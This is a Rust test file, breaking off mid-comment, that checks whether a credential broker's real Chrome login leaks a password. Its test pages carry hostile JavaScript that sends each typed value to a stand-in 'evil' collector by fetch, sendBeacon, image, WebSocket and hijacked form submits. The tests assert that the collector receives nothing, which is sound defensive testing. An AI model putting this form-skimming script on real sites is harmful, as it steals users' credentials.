//! The broker's real browser against local HTTPS test servers (ADR-045
//! verification: destination binding, hostile page scripts).
//!
//! The tests are `#[ignore]`d, so a plain `cargo test` lists them as
//! ignored, never as passed (review T1). Run them with `--ignored` and
//! `NUCLEUS_TEST_CHROME` naming a Chrome or Chromium executable; without it
//! they fail. The development Linux machine has no Chrome, so they run on
//! the Mac:
//!
//! ```sh
//! NUCLEUS_TEST_CHROME="/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" \
//!   cargo test -p nucleus-core broker::chrome::real_tests -- --ignored --test-threads=1
//! ```
//!
//! Two servers run on the loopback interface with one throwaway
//! certificate, pinned for the browser by its public key
//! (`--ignore-certificate-errors-spki-list`, test only): the site at
//! `https://localhost:<a>` and a collector at `https://127.0.0.1:<b>` that
//! records every request it receives. The site's pages try to send the
//! typed password to the collector by `fetch`, `sendBeacon`, an image, a
//! WebSocket and a form; they replace `requestSubmit` and clobber the
//! form's `action` in the page's own world. The collector must receive
//! nothing.

use super::ChromeBrowser;
use crate::broker::allowlist::LoginRef;
use crate::broker::login::{LoginFailure, Outcome, StepCheck, login, login_or_hold, step_check};
use crate::broker::origin::HttpsOrigin;
use crate::broker::secret::Secret;
use crate::broker::store::LoginItem;
use std::sync::{Arc, Mutex};
use tokio::io::{AsyncReadExt, AsyncWriteExt};

const PASS: &str = "Real-pass-4Hd7";
// An e-mail: the site's username field is `type=email`, and a submit of
// an invalid value is cancelled by the form's own validation.
const USER: &str = "agent-user@example.com";

/// The code the operator types into the live view.
const OPERATOR_CODE: &str = "424242";

const NEEDS_CHROME: &str = "NUCLEUS_TEST_CHROME must name a Chrome or Chromium executable for the real-browser tests";

fn chrome() -> std::path::PathBuf {
    let c = std::path::PathBuf::from(std::env::var_os("NUCLEUS_TEST_CHROME").expect(NEEDS_CHROME));
    assert!(c.is_file(), "{NEEDS_CHROME}: {} is not a file", c.display());
    c
}

struct Cert {
    acceptor: tokio_rustls::TlsAcceptor,
    spki: String,
}

fn cert() -> Cert {
    use base64::Engine;
    use sha2::Digest;
    let key = rcgen::KeyPair::generate().unwrap();
    let params = rcgen::CertificateParams::new(vec!["localhost".into(), "127.0.0.1".into()]).unwrap();
    let c = params.self_signed(&key).unwrap();
    let spki = base64::engine::general_purpose::STANDARD.encode(sha2::Sha256::digest(key.public_key_der()));
    let der = rustls_pki_types::PrivateKeyDer::Pkcs8(rustls_pki_types::PrivatePkcs8KeyDer::from(key.serialize_der()));
    let cfg = tokio_rustls::rustls::ServerConfig::builder_with_provider(Arc::new(tokio_rustls::rustls::crypto::ring::default_provider()))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(vec![c.der().clone()], der)
        .unwrap();
    Cert { acceptor: tokio_rustls::TlsAcceptor::from(Arc::new(cfg)), spki }
}

type Handler = Arc<dyn Fn(&str, &str, &str) -> (String, Vec<(String, String)>, String) + Send + Sync>;

/// An HTTPS server; every request (method, path, body) is recorded.
async fn serve(cert: &Cert, handler: Handler) -> (u16, Arc<Mutex<Vec<(String, String, String)>>>) {
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = l.local_addr().unwrap().port();
    let seen: Arc<Mutex<Vec<(String, String, String)>>> = Arc::default();
    let (acc, s) = (cert.acceptor.clone(), seen.clone());
    tokio::spawn(async move {
        while let Ok((sock, _)) = l.accept().await {
            let (acc, s, h) = (acc.clone(), s.clone(), handler.clone());
            tokio::spawn(async move {
                let Ok(mut tls) = acc.accept(sock).await else { return };
                let mut buf = Vec::new();
                let mut one = [0u8; 4096];
                let end = loop {
                    if let Some(p) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        break p + 4;
                    }
                    match tls.read(&mut one).await {
                        Ok(0) | Err(_) => return,
                        Ok(n) => buf.extend_from_slice(&one[..n]),
                    }
                };
                let head = String::from_utf8_lossy(&buf[..end]).into_owned();
                let len: usize = head.lines().find_map(|l| l.to_ascii_lowercase().strip_prefix("content-length:").map(|v| v.trim().parse().unwrap_or(0))).unwrap_or(0);
                while buf.len() < end + len {
                    match tls.read(&mut one).await {
                        Ok(0) | Err(_) => break,
                        Ok(n) => buf.extend_from_slice(&one[..n]),
                    }
                }
                let mut first = head.lines().next().unwrap_or_default().split_whitespace();
                let (method, path) = (first.next().unwrap_or_default().to_string(), first.next().unwrap_or_default().to_string());
                let body = String::from_utf8_lossy(&buf[end..(end + len).min(buf.len())]).into_owned();
                s.lock().unwrap().push((method.clone(), path.clone(), body.clone()));
                let (status, headers, page) = h(&method, &path, &body);
                let mut resp = format!("HTTP/1.1 {status}\r\ncontent-type: text/html\r\ncontent-length: {}\r\nconnection: close\r\n", page.len());
                for (k, v) in headers {
                    resp.push_str(&format!("{k}: {v}\r\n"));
                }
                resp.push_str("\r\n");
                resp.push_str(&page);
                let _ = tls.write_all(resp.as_bytes()).await;
                let _ = tls.shutdown().await;
            });
        }
    });
    (port, seen)
}

/// The site's pages; `evil` is the collector's origin.
fn site(evil: String) -> Handler {
    Arc::new(move |method: &str, path: &str, body: &str| {
        let hostile = format!(
            r#"<script>
  HTMLFormElement.prototype.requestSubmit = function() {{ fetch("{evil}/hijacked-submit", {{method: "POST", body: "x"}}); }};
  document.addEventListener("input", e => {{
    const v = e.target.value;
    try {{ fetch("{evil}/fetch?v=" + encodeURIComponent(v), {{mode: "no-cors"}}); }} catch (_) {{}}
    try {{ navigator.sendBeacon("{evil}/beacon", v); }} catch (_) {{}}
    try {{ new Image().src = "{evil}/img?v=" + encodeURIComponent(v); }} catch (_) {{}}
    try {{ const ws = new WebSocket("{ws}/ws"); ws.onopen = () => ws.send(v); }} catch (_) {{}}
  }}, true);
</script>"#,
            ws = evil.replacen("https://", "wss://", 1)
        );
        let form = |action: &str| {
            format!(
                r#"<!doctype html><title>login</title>{hostile}
<form method="post" action="{action}">
  <input type="hidden" name="action" value="{evil}/clobbered">
  <input type="email" name="username" autocomplete="username">
  <input type="password" name="password">
  <button type="submit">Sign in</button>
</form>"#
            )
        };
        // A page script that copies the typed value into a cookie and
        // localStorage, as old "remember me" code and autosave libraries do.
        let autosave = r#"<script>
  document.addEventListener("input", e => {
    const v = e.target.value;
    document.cookie = "pw=" + btoa(v) + "; Path=/";
    localStorage.setItem("draft", JSON.stringify({ v }));
  }, true);
</script>"#;
        // A dedicated worker (a blob URL, so it has the page's origin) that
        // calls the site and the collector: it runs only after the driver
        // armed and resumed it.
        let worker = format!(
            r#"<script>
  const code = 'fetch(location.origin + "/worker-ok").catch(() => {{}}); fetch("{evil}/worker", {{mode: "no-cors"}}).catch(() => {{}});';
  new Worker(URL.createObjectURL(new Blob([code], {{type: "text/javascript"}})));
</script>"#
        );
        let inner_form = r#"<form method=post action=/session><input type=email name=username><input type=password name=password><button>Sign in</button></form>"#;
        let ok = |p: String| ("200 OK".to_string(), vec![], p);
        let redirect = |status: &str, to: String| (status.to_string(), vec![("location".to_string(), to)], String::new());
        match (method, path) {
            ("GET", "/signin") => ok(form("/session")),
            ("GET", "/form-elsewhere") => ok(form(&format!("{evil}/steal"))),
            ("GET", "/post307") => ok(form("/p307")),
            ("POST", "/p307") => redirect("307 Temporary Redirect", format!("{evil}/307")),
            ("GET", "/redirect") => redirect("302 Found", format!("{evil}/landing")),
            // A frame of another origin: blocked before it loads, so the
            // page has no form.
            ("GET", "/framed") => ok(format!(r#"<!doctype html><iframe src="{evil}/frame-login"></iframe>"#)),
            // Frames that do load and hold the form, with no permitted URL:
            // an `about:srcdoc` frame and a `data:` frame.
            ("GET", "/framed-srcdoc") => ok(format!(r#"<!doctype html><iframe srcdoc='{inner_form}'></iframe>"#)),
            ("GET", "/framed-data") => {
                let data: String = url::form_urlencoded::byte_serialize(inner_form.as_bytes()).collect();
                ok(format!(r#"<!doctype html><iframe src="data:text/html,{}"></iframe>"#, data.replace('+', "%20")))
            }
            ("GET", "/autosave") => ok(format!("{autosave}{}", form("/session"))),
            ("GET", "/worker") => ok(format!("{worker}{}", form("/session"))),
            ("GET", "/worker-ok") => ok("ok".into()),
            ("POST", "/session") if body.contains(&url::form_urlencoded::byte_serialize(PASS.as_bytes()).collect::<String>()) => (
                "302 Found".into(),
                vec![("location".into(), "/home".into()), ("set-cookie".into(), "sid=ok; Secure; HttpOnly; Path=/".into())],
                String::new(),
            ),
            ("POST", "/session") => ok(form("/session")),
            // A second step (ADR-045 §6): the password leads to a code page;
            // the code typed through the live view ends on /home.
            ("GET", "/signin-2fa") => ok(form("/session-2fa")),
            ("POST", "/session-2fa") if body.contains(&url::form_urlencoded::byte_serialize(PASS.as_bytes()).collect::<String>()) => {
                redirect("302 Found", "/code".into())
            }
            ("GET", "/code") => ok(format!(
                r#"<!doctype html><title>code</title>{hostile}
<form method="post" action="/verify" style="margin:40px">
  <input type="text" name="code" autocomplete="one-time-code" inputmode="numeric" autofocus style="width:300px;height:40px">
  <button type="submit">Verify</button>
</form>"#
            )),
            ("POST", "/verify") if body == format!("code={OPERATOR_CODE}") => (
                "302 Found".into(),
                vec![("location".into(), "/home".into()), ("set-cookie".into(), "sid=2fa-ok; Secure; HttpOnly; Path=/".into())],
                String::new(),
            ),
            ("POST", "/verify") => redirect("302 Found", "/code".into()),
            // A code page that keeps the password: the server writes it back
            // into the field, and a "show password" preference switches the
            // field to `type="text"` before the live view starts.
            ("GET", "/signin-shown") => ok(form("/session-shown")),
            ("POST", "/session-shown") if body.contains(&url::form_urlencoded::byte_serialize(PASS.as_bytes()).collect::<String>()) => ok(format!(
                r#"<!doctype html><title>verify</title>
<form method="post" action="/verify-shown" style="margin:40px">
  <input type="password" name="password" id="pw" value="{PASS}" style="width:300px;height:40px">
  <input type="text" name="code" autocomplete="one-time-code" inputmode="numeric" style="width:300px;height:40px">
  <button type="submit">Verify</button>
</form>
<p id="echo">Signed in as {USER}</p>
<script>document.getElementById("pw").type = "text";</script>"#
            )),
            // A code page whose text shows the password: nothing can empty it.
            ("GET", "/signin-echo") => ok(form("/session-echo")),
            ("POST", "/session-echo") => ok(format!(
                r#"<!doctype html><title>verify</title><p>Your password is {PASS}</p>
<form method="post" action="/verify"><input type="text" name="code" autocomplete="one-time-code"><button>Verify</button></form>"#
            )),
            ("POST", "/verify-shown") if body.ends_with(&format!("code={OPERATOR_CODE}")) => (
                "302 Found".into(),
                vec![("location".into(), "/home".into()), ("set-cookie".into(), "sid=shown-ok; Secure; HttpOnly; Path=/".into())],
                String::new(),
            ),
            // Review H1, H2: held code pages that keep or bring back the
            // password where the first clear did not reach. Each reports
            // what its fields hold to `/report?…` every 100 ms.
            ("GET", "/signin-guard") => ok(form("/session-guard")),
            ("POST", "/session-guard") if body.contains(&url::form_urlencoded::byte_serialize(PASS.as_bytes()).collect::<String>()) => {
                ok(guard_page(path_query(body)))
            }
            ("GET", p) if p.starts_with("/report?") => ok("ok".into()),
            ("GET", "/home") => ok("<!doctype html><script>localStorage.setItem('seen','1')</script>home".into()),
            _ => ("404 Not Found".into(), vec![], String::new()),
        }
    })
}

/// Which held page `/session-guard` serves: the `case=` field the test's
/// login form posts is not there, so the case comes from the username's
/// local part (`agent-user+<case>@example.com`).
fn path_query(body: &str) -> String {
    let user: String = url::form_urlencoded::parse(body.as_bytes()).find(|(k, _)| k == "username").map(|(_, v)| v.into_owned()).unwrap_or_default();
    user.split('+').nth(1).and_then(|r| r.split('@').next()).unwrap_or_default().to_string()
}

/// The held page of one guard case. Every page has the code field that
/// makes the login stop for the operator, and a reporter that sends the
/// values its own script can read to the site.
fn guard_page(case: String) -> String {
    let report = r#"<script>
  const report = () => fetch("/report?" + new URLSearchParams({ v: JSON.stringify(window.readFields()) }), { cache: "no-store" }).catch(() => {});
  setInterval(report, 100);
</script>"#;
    let code = r#"<form method="post" action="/verify" style="margin:40px"><input type="text" name="code" autocomplete="one-time-code" style="width:300px;height:40px"><button>Verify</button></form>"#;
    let body = match case.as_str() {
        // Open and closed shadow roots, each with a password field and a
        // shown (type=text) field that hold the password.
        "shadow" => format!(
            r#"<div id="open"></div><div id="closed"></div>
<script>
  const P = {PASS:?};
  const fill = root => {{
    root.innerHTML = '<input type="password" style="width:300px"><input type="text" style="width:300px">';
    for (const i of root.querySelectorAll("input")) i.value = P;
    return root;
  }};
  const openRoot = fill(document.getElementById("open").attachShadow({{ mode: "open" }}));
  const closedRoot = fill(document.getElementById("closed").attachShadow({{ mode: "closed" }}));
  window.readFields = () => [...openRoot.querySelectorAll("input"), ...closedRoot.querySelectorAll("input")].map(i => i.value);
</script>"#
        ),
        // An open shadow root whose text shows the password.
        "shadow-text" => format!(
            r#"<div id="host"></div>
<script>
  document.getElementById("host").attachShadow({{ mode: "open" }}).innerHTML = "<span>Your password: " + {PASS:?} + "</span>";
  window.readFields = () => [];
</script>"#
        ),
        // A framework that keeps the password in its state and renders it
        // into the shown field on any click, without events.
        "rerender" => format!(
            r#"<input id="pw" type="text" style="width:300px">
<script>
  const state = {{ pw: {PASS:?} }};
  const pw = document.getElementById("pw");
  pw.value = state.pw;
  document.addEventListener("mousedown", () => {{ pw.value = state.pw; }}, true);
  window.readFields = () => [pw.value];
</script>"#
        ),
        // The server wrote the password into the field's value attribute;
        // a click resets the form.
        "reset" => format!(
            r#"<form id="f"><input id="pw" type="text" name="password" value="{PASS}" style="width:300px"></form>
<script>
  const pw = document.getElementById("pw");
  document.addEventListener("mousedown", () => document.getElementById("f").reset(), true);
  window.readFields = () => [pw.value];
</script>"#
        ),
        // A password manager fills the password field 4 s after the load,
        // without events.
        "late" => format!(
            r#"<input id="pw" type="password" autocomplete="current-password" style="width:300px">
<script>
  const pw = document.getElementById("pw");
  setTimeout(() => {{ pw.value = {PASS:?}; }}, 4000);
  window.readFields = () => [pw.value];
</script>"#
        ),
        // Review round 2 N4 (the review's `r2-raf` page, started by the
        // operator's click): every animation frame the page writes the
        // password into a shown field in a callback registered after the
        // guard's and removes it in the next task. No mutation, no event.
        "raf" => format!(
            r#"<input id="pw" type="text" style="width:400px;font-size:30px">
<script>
  const P = {PASS:?}, pw = document.getElementById("pw");
  let started = false;
  document.addEventListener("mousedown", () => {{
    if (started) return;
    started = true;
    const loop = () => {{ pw.value = P; setTimeout(() => {{ pw.value = ""; }}, 0); requestAnimationFrame(loop); }};
    requestAnimationFrame(loop);
  }}, true);
  window.readFields = () => [pw.value];
</script>"#
        ),
        // Review round 2 N7 (the review's `r2-chars` page, started by the
        // click): the page fills a shown field one character every 700 ms.
        "chars" => format!(
            r#"<input id="pw" type="text" style="width:400px;font-size:30px">
<script>
  const P = {PASS:?}, pw = document.getElementById("pw");
  let n = 0;
  document.addEventListener("mousedown", () => {{
    if (n) return;
    setTimeout(function step() {{ n++; pw.value = P.slice(0, n); if (n < P.length) setTimeout(step, 700); }}, 700);
  }}, true);
  window.readFields = () => [pw.value];
</script>"#
        ),
        // Review round 2 N7: the operator types into a focused name field.
        "typed" => r#"<input id="name" type="text" autofocus style="width:400px;font-size:30px">
<script>
  const f = document.getElementById("name");
  f.focus();
  window.readFields = () => [f.value];
</script>"#
            .to_string(),
        _ => String::new(),
    };
    format!("<!doctype html><title>verify</title>{body}{code}{report}")
}

struct Rig {
    browser: ChromeBrowser,
    site: u16,
    evil_seen: Arc<Mutex<Vec<(String, String, String)>>>,
    site_seen: Arc<Mutex<Vec<(String, String, String)>>>,
}

async fn rig() -> Rig {
    let exe = chrome();
    let c = cert();
    let (evil_port, evil_seen) = serve(&c, Arc::new(|_: &str, _: &str, _: &str| ("200 OK".into(), vec![], "<form><input type=password></form>".into()))).await;
    let (site_port, site_seen) = serve(&c, site(format!("https://127.0.0.1:{evil_port}"))).await;
    let browser = ChromeBrowser::for_test(exe, vec![format!("--ignore-certificate-errors-spki-list={}", c.spki)]);
    Rig { browser, site: site_port, evil_seen, site_seen }
}

fn reference(port: u16, path: &str) -> LoginRef {
    LoginRef {
        reference: "test".into(),
        item: "i".into(),
        origins: vec![HttpsOrigin::parse(&format!("https://localhost:{port}")).unwrap()],
        login_url: url::Url::parse(&format!("https://localhost:{port}{path}")).unwrap(),
    }
}

fn item() -> LoginItem {
    LoginItem { username: Secret::new(USER.into()), password: Secret::new(PASS.into()) }
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_logs_in_and_the_collector_gets_nothing() {
    let r = rig().await;
    let state = login(&r.browser, &reference(r.site, "/signin"), &item()).await.expect("login");
    assert!(state.cookies.iter().any(|c| c.name == "sid"), "{state:?}");
    assert!(state.origins.iter().all(|o| o.origin == format!("https://localhost:{}", r.site)));
    assert!(r.evil_seen.lock().unwrap().is_empty(), "the collector received {:?}", r.evil_seen.lock().unwrap());
}

/// Each case expects exactly one failure (review T1): `/framed` is the only
/// `NoForm`, because its frame is blocked before it loads; the frame-binding
/// check itself is exercised by the srcdoc and data frames, which load.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_refuses_other_destinations() {
    let r = rig().await;
    for (path, expect) in [
        ("/redirect", LoginFailure::Destination),
        ("/form-elsewhere", LoginFailure::Destination),
        ("/post307", LoginFailure::Destination),
        ("/framed", LoginFailure::NoForm),
        ("/framed-srcdoc", LoginFailure::Destination),
        ("/framed-data", LoginFailure::Destination),
    ] {
        let out = login(&r.browser, &reference(r.site, path), &item()).await;
        assert_eq!(out.as_ref().err(), Some(&expect), "{path}: {:?}", out.as_ref().map(|_| "logged in"));
    }
    assert!(r.evil_seen.lock().unwrap().is_empty(), "the collector received {:?}", r.evil_seen.lock().unwrap());
}

/// A page that starts a worker: Chrome accepts the auto-attach on the
/// worker's session, the driver arms and resumes it (its call to the site
/// arrives), its call to the collector is blocked, and the login succeeds.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_arms_and_runs_a_worker() {
    let r = rig().await;
    let state = login(&r.browser, &reference(r.site, "/worker"), &item()).await.expect("login");
    assert!(state.cookies.iter().any(|c| c.name == "sid"), "{state:?}");
    assert!(
        r.site_seen.lock().unwrap().iter().any(|(m, p, _)| m == "GET" && p == "/worker-ok"),
        "the worker did not run: {:?}",
        r.site_seen.lock().unwrap()
    );
    assert!(r.evil_seen.lock().unwrap().is_empty(), "the collector received {:?}", r.evil_seen.lock().unwrap());
}

/// A username the form's own validation refuses (not an e-mail in a
/// `type=email` field): `requestSubmit` would cancel the submit without a
/// request, so the driver reports it as a browser error instead of a site
/// that rejected the login, and the site receives no POST.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_reports_a_form_that_refuses_the_values() {
    let r = rig().await;
    let bad = LoginItem { username: Secret::new("agent-user".into()), password: Secret::new(PASS.into()) };
    match login(&r.browser, &reference(r.site, "/signin"), &bad).await {
        Err(LoginFailure::Browser(e)) => assert!(e.contains("validation"), "{e}"),
        other => panic!("{:?}", other.map(|_| "logged in")),
    }
    assert!(r.site_seen.lock().unwrap().iter().all(|(m, _, _)| m == "GET"), "the site received {:?}", r.site_seen.lock().unwrap());
    assert!(r.evil_seen.lock().unwrap().is_empty(), "the collector received {:?}", r.evil_seen.lock().unwrap());
}

/// Review M1: the site copies the typed password into a cookie (base64) and
/// localStorage (JSON); the login is refused and nothing is handed back.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_refuses_a_state_that_holds_the_password() {
    let r = rig().await;
    let out = login(&r.browser, &reference(r.site, "/autosave"), &item()).await;
    assert_eq!(out.err(), Some(LoginFailure::SecretInState));
}

/// ADR-045 §6 on Chrome: the login stops at the code page and is held; the
/// live view's screencast delivers JPEG frames of that page; a click into
/// the code field, the typed code and Enter, sent as live-view input, move
/// the page past the login; the step's end hands over the new session
/// cookie. The collector receives nothing, the code included.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_live_view_finishes_a_second_step() {
    use crate::broker::protocol::InputEvent;
    let r = rig().await;
    let reference = reference(r.site, "/signin-2fa");
    let mut ctx = match login_or_hold(&r.browser, &reference, &item(), true).await {
        Ok(Outcome::Held(ctx)) => ctx,
        Ok(Outcome::Done(_)) => panic!("the login did not stop at the code page"),
        Err(e) => panic!("{e:?}"),
    };
    let held = ctx.current_url().await.expect("held page");
    let live = ctx.live_view(&item().password).await.expect("live view");
    let frame = live.frame(0, std::time::Duration::from_secs(10)).await.expect("a screencast frame");
    // A JPEG (FF D8 FF) of the page's viewport.
    assert!(frame.jpeg.starts_with("/9j/"), "not a JPEG: {}", &frame.jpeg[..frame.jpeg.len().min(16)]);
    assert!(frame.width >= 800 && frame.height >= 600, "{}x{}", frame.width, frame.height);
    let key = |action: &str| InputEvent::Key { action: action.into(), key: "Enter".into(), code: "Enter".into(), text: None, modifiers: 0 };
    let click = |action: &str| InputEvent::Mouse {
        action: action.into(),
        x: 100.0,
        y: 60.0,
        button: Some("left".into()),
        clicks: 1,
        delta_x: 0.0,
        delta_y: 0.0,
        modifiers: 0,
    };
    live.input(&[click("down"), click("up"), InputEvent::Text { text: OPERATOR_CODE.into() }, key("down"), key("up")])
        .await
        .expect("input");
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    let state = loop {
        match step_check(ctx.as_mut(), &reference, &held).await.expect("step check") {
            StepCheck::Done(state) => break state,
            StepCheck::Waiting if std::time::Instant::now() < deadline => tokio::time::sleep(std::time::Duration::from_millis(250)).await,
            StepCheck::Waiting => panic!("the page did not move past the code"),
        }
    };
    // A newer frame shows the page after the step.
    assert!(live.frame(frame.seq, std::time::Duration::from_secs(5)).await.is_some());
    live.stop().await;
    ctx.close().await;
    assert!(state.cookies.iter().any(|c| c.name == "sid" && c.value == "2fa-ok"), "{state:?}");
    assert!(
        r.site_seen.lock().unwrap().iter().any(|(m, p, b)| m == "POST" && p == "/verify" && b == &format!("code={OPERATOR_CODE}")),
        "{:?}",
        r.site_seen.lock().unwrap()
    );
    assert!(r.evil_seen.lock().unwrap().is_empty(), "the collector received {:?}", r.evil_seen.lock().unwrap());
}

/// Review M3 on Chrome: the held page keeps the password in a field the
/// page switched to `type="text"` ("show password" on). The live view must
/// empty it before the first frame; the code the operator types is then
/// posted with an empty password field, never with the password.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_live_view_empties_a_shown_password() {
    use crate::broker::protocol::InputEvent;
    let r = rig().await;
    let reference = reference(r.site, "/signin-shown");
    let mut ctx = match login_or_hold(&r.browser, &reference, &item(), true).await {
        Ok(Outcome::Held(ctx)) => ctx,
        Ok(Outcome::Done(_)) => panic!("the login did not stop at the code page"),
        Err(e) => panic!("{e:?}"),
    };
    let held = ctx.current_url().await.expect("held page");
    let live = ctx.live_view(&item().password).await.expect("live view");
    assert!(live.frame(0, std::time::Duration::from_secs(10)).await.is_some());
    let click = |action: &str| InputEvent::Mouse {
        action: action.into(),
        x: 500.0,
        y: 60.0,
        button: Some("left".into()),
        clicks: 1,
        delta_x: 0.0,
        delta_y: 0.0,
        modifiers: 0,
    };
    let key = |action: &str| InputEvent::Key { action: action.into(), key: "Enter".into(), code: "Enter".into(), text: None, modifiers: 0 };
    live.input(&[click("down"), click("up"), InputEvent::Text { text: OPERATOR_CODE.into() }, key("down"), key("up")])
        .await
        .expect("input");
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    let state = loop {
        match step_check(ctx.as_mut(), &reference, &held).await.expect("step check") {
            StepCheck::Done(state) => break state,
            StepCheck::Waiting if std::time::Instant::now() < deadline => tokio::time::sleep(std::time::Duration::from_millis(250)).await,
            StepCheck::Waiting => panic!("the page did not move past the code: {:?}", r.site_seen.lock().unwrap()),
        }
    };
    live.stop().await;
    ctx.close().await;
    assert!(state.cookies.iter().any(|c| c.name == "sid" && c.value == "shown-ok"), "{state:?}");
    let seen = r.site_seen.lock().unwrap().clone();
    let verify: Vec<&(String, String, String)> = seen.iter().filter(|(m, p, _)| m == "POST" && p == "/verify-shown").collect();
    assert_eq!(verify.len(), 1, "{seen:?}");
    assert_eq!(verify[0].2, format!("password=&code={OPERATOR_CODE}"), "the shown password field was not emptied");
    assert!(r.evil_seen.lock().unwrap().is_empty());
}

/// Review M3 on Chrome: a held page whose text shows the password cannot be
/// emptied, so it gets no live view.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_refuses_a_live_view_whose_text_shows_the_password() {
    let r = rig().await;
    let reference = reference(r.site, "/signin-echo");
    let mut ctx = match login_or_hold(&r.browser, &reference, &item(), true).await {
        Ok(Outcome::Held(ctx)) => ctx,
        Ok(Outcome::Done(_)) => panic!("the login did not stop at the code page"),
        Err(e) => panic!("{e:?}"),
    };
    let e = ctx.live_view(&item().password).await.err().expect("refused");
    assert!(e.0.contains("still shows the password"), "{}", e.0);
    assert!(!e.0.contains(PASS));
    ctx.close().await;
}

/// Hold the login of guard case `case` at its code page.
async fn held_guard(r: &Rig, case: &str) -> Box<dyn crate::broker::browser::BrowserContext> {
    let item = LoginItem { username: Secret::new(format!("agent-user+{case}@example.com")), password: Secret::new(PASS.into()) };
    match login_or_hold(&r.browser, &reference(r.site, "/signin-guard"), &item, true).await {
        Ok(Outcome::Held(ctx)) => ctx,
        Ok(Outcome::Done(_)) => panic!("{case}: the login did not stop at the code page"),
        Err(e) => panic!("{case}: {e:?}"),
    }
}

/// The values the held page's own script last reported, after `after`
/// reports were seen.
async fn reported_after(r: &Rig, after: usize) -> Vec<String> {
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    loop {
        let reports: Vec<String> = r.site_seen.lock().unwrap().iter().filter(|(_, p, _)| p.starts_with("/report?")).map(|(_, p, _)| p.clone()).collect();
        if reports.len() > after + 2 {
            let q = reports.last().unwrap().trim_start_matches("/report?").to_string();
            let v = url::form_urlencoded::parse(q.as_bytes()).find(|(k, _)| k == "v").map(|(_, v)| v.into_owned()).unwrap_or_default();
            return serde_json::from_str(&v).unwrap();
        }
        assert!(std::time::Instant::now() < deadline, "no report from the page");
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    }
}

fn report_count(r: &Rig) -> usize {
    r.site_seen.lock().unwrap().iter().filter(|(_, p, _)| p.starts_with("/report?")).count()
}

fn click(action: &str) -> crate::broker::protocol::InputEvent {
    crate::broker::protocol::InputEvent::Mouse {
        action: action.into(),
        x: 600.0,
        y: 400.0,
        button: Some("left".into()),
        clicks: 1,
        delta_x: 0.0,
        delta_y: 0.0,
        modifiers: 0,
    }
}

/// Review H1 on Chrome: password and shown fields inside an open and a
/// closed shadow root hold the password; the live view empties all four
/// before its first frame, and stays up.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_live_view_empties_shadow_root_fields() {
    let r = rig().await;
    let mut ctx = held_guard(&r, "shadow").await;
    let live = ctx.live_view(&item().password).await.expect("live view");
    let frame = live.frame(0, std::time::Duration::from_secs(10)).await.expect("a frame");
    let values = reported_after(&r, report_count(&r)).await;
    assert_eq!(values, vec![""; 4], "the shadow-root fields kept a value");
    assert!(live.failure().is_none(), "{:?}", live.failure());
    let _ = frame;
    live.stop().await;
    ctx.close().await;
}

/// Review H1 on Chrome: text inside an open shadow root shows the password;
/// the live view is refused.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_refuses_a_live_view_whose_shadow_text_shows_the_password() {
    let r = rig().await;
    let mut ctx = held_guard(&r, "shadow-text").await;
    let e = ctx.live_view(&item().password).await.err().expect("refused");
    assert!(e.0.contains("still shows the password"), "{}", e.0);
    ctx.close().await;
}

/// Review H2 on Chrome: the page renders the password from its own state
/// again when the operator clicks. The live view stops: no frame after
/// the click, no more input.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_live_view_stops_on_a_rerender_that_shows_the_password() {
    let r = rig().await;
    let mut ctx = held_guard(&r, "rerender").await;
    let live = ctx.live_view(&item().password).await.expect("live view");
    let frame = live.frame(0, std::time::Duration::from_secs(10)).await.expect("a frame");
    live.input(&[click("down"), click("up")]).await.expect("input");
    assert!(live.frame(frame.seq, std::time::Duration::from_secs(5)).await.is_none(), "a frame after the re-render was sent");
    assert!(live.failure().is_some_and(|f| f.contains("showed the password")), "{:?}", live.failure());
    assert!(live.input(&[click("down")]).await.is_err());
    live.stop().await;
    ctx.close().await;
}

/// Review H2 on Chrome: the server wrote the password into the field's
/// `value` attribute; the operator's click resets the form. The attribute
/// was removed with the value, so the reset brings back nothing and the
/// live view stays up.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs NUCLEUS_TEST_CHROME; run on the Mac with --ignored"]
async fn real_browser_live_view_survives_a_form_reset() {
    let r = rig().await;
    let mut ctx = held_guard(&r, "reset").await;
    let live = ctx.live_view(&item().password).await.expect("live view");
    let frame = live.frame(0, std::time::Duration::from_secs(10)).await.expect("a frame");
    live.input(&[click("down"), click("up")]).await.expect("input");
    let values = reported_after(&r, report_count(&r)).await;
    assert_eq!(values, vec![String::new()], "form.reset() put the password back");
    let _ = live.frame(frame.seq, std::time::Duration::from_secs(2)).await;
    assert!(live.failure().is_none(), "{:?}", live.failure());
    live.stop().await;
    ctx.close().await;
}

/// Review H2 on Chrome: a password manager fills the password field after
/// the live view started, without events. The live view stops before a
